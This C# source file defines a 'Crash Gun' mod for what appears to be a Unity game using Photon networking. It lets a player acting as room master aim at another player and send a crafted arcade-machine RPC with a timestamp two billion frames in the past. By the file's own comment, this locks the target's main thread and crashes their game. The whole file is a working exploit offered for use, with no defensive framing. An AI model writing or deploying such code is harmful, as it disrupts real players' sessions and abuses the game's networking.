using hamburbur.Libs;
using hamburbur.Mod_Backend;
using hamburbur.Tools;
using Photon.Pun;
using Photon.Realtime;
using UnityEngine;

namespace hamburbur.Mods.OP;

[hamburburmod("Crash Gun [M]", "Crash people, you must be master", ButtonType.Togglable, AccessSetting.Public, EnabledType.Disabled, 0)]
public class MasterCrashGun : hamburburmod
{
    // Creates a 2billion frame loop on their main thread
    private const double Ticks = 2000000000.0;
    private const    double FrameDuration = 1.0 / 30.0;
    
    private readonly GunLib gunLib        = new() { ShouldFollow = true, };

    private bool wasShooting;

    protected override void Start() => gunLib.Start();

    protected override void LateUpdate()
    {
        gunLib.LateUpdate();

        if (!gunLib.IsShooting || !gunLib.ChosenRig)
        {
            wasShooting = false;

            return;
        }

        if (wasShooting)
            return;

        wasShooting = true;

        Crash(gunLib.ChosenRig.GetNetPlayer().ActorNumber);
    }

    private static object[] Payload() =>
    [
            (short)0, (short)0, (short)0, (short)0, (short)0, (short)0,
            (byte)0, (short)0, (short)0, 0, (byte)0, false,
    ];

    private static bool Valid(out PhotonView view)
    {
        view = null;

        if (!PhotonNetwork.InRoom || !PhotonNetwork.IsMasterClient) return false;
        ArcadeMachine machine = Object.FindAnyObjectByType<ArcadeMachine>();

        if (!machine) return false;
        view = machine.GetComponent<PhotonView>();

        return view;
    }

    private static double Timestamp(double ticks) => PhotonNetwork.Time - ticks * FrameDuration;

    public static bool Crash(int actorNumber)
    {
        if (!Valid(out PhotonView view)) return false;
        Player target = PhotonNetwork.CurrentRoom.GetPlayer(actorNumber);

        if (target == null) return false;
        view.RPC("ArcadeGame_JoinGameData_RPC", target, Timestamp(Ticks), 0, Payload());

        return true;
    }

    protected override void OnDisable()
    {
        gunLib.OnDisable();
        wasShooting = false;
    }
}